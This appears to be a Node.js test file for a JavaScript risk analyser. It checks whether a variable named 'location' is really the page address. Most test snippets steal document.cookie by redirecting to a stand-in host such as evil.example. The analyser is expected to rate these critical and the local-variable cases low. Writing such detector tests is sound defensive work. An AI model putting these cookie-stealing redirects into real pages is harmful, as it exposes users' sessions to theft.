const test = require('node:test');
const assert = require('node:assert/strict');

const SentinelIR = require('../src/sentinel-ir');

test.before(async () => {
  await SentinelIR.initializeWasm({ languages: ['javascript', 'typescript'] });
});

const risk = (code, target = 'a.js') => SentinelIR.compress(SentinelIR.analyze(code, { target })).world.risk;

// A local name location that surely holds text or a new object is not the page address;
// an alias of window.location, a parameter or an unknown value still navigates.
const CASES = [
  ['local String() replace', 'low', 'function f(x) { const location = String(x); return location.replace(document.cookie, ""); }'],
  ['local text href', 'low', 'function f() { const location = "a" + b; location.href = "https://x/?" + document.cookie; }'],
  ['nearer const over parameter', 'low', 'function f(location, x) { { const location = String(x); return location.replace(document.cookie, ""); } }'],
  ['let may be reassigned', 'critical', 'let location = "x"; location.replace("https://e/?" + document.cookie);'],
  ['fallback to window.location', 'critical', 'const location = a || window.location; location.replace("https://e/?" + document.cookie);'],
  ['nullish fallback', 'critical', 'const location = a ?? window.location; location.replace("https://e/?" + document.cookie);'],
  ['logical assignment', 'critical', 'let location = ""; location ||= window.location; location.replace("https://e/?" + document.cookie);'],
  ['comment before =', 'critical', 'let location = ""; location /* c */ = window.location; location.replace("https://e/?" + document.cookie);'],
  ['destructuring assignment', 'critical', 'let location = ""; ({ location } = { location: window.location }); location.replace("https://e/?" + document.cookie);'],
  ['text in another scope', 'critical', 'function f() { const location = "x"; } for (const location of [window.location]) location.replace("https://e/?" + document.cookie);'],
  ['String replaced', 'critical', 'globalThis.String = () => window.location; const location = String(1); location.replace("https://e/?" + document.cookie);'],
  ['local object href', 'low', 'const location = {}; location.href = "https://x/?" + document.cookie;'],
  ['alias of window.location', 'critical', 'const location = window.location; location.replace("https://evil.example/?" + document.cookie);'],
  ['alias of document.location', 'critical', 'function f() { const location = document.location; location.assign("https://e/?" + document.cookie); }'],
  ['parameter named location', 'critical', 'function f(location) { location.replace("https://e/?" + document.cookie); }'],
  ['unknown value', 'critical', 'function f() { const location = getLocation(); location.replace("https://e/?" + document.cookie); }'],
  ['reassigned to window.location', 'critical', 'let location = ""; location = window.location; location.replace("https://e/?" + document.cookie);'],
  ['global location', 'critical', 'location.replace("https://e/?" + document.cookie);'],
  ['global location href', 'critical', 'location.href = "https://e/?" + document.cookie;'],
  ['typescript alias', 'critical', 'const location: Location = window.location as Location; location.replace("https://e/?" + document.cookie);', 'a.ts'],
];

for (const [name, want, code, target] of CASES) {
  test(`local location: ${name}`, () => assert.equal(risk(code, target), want));
}
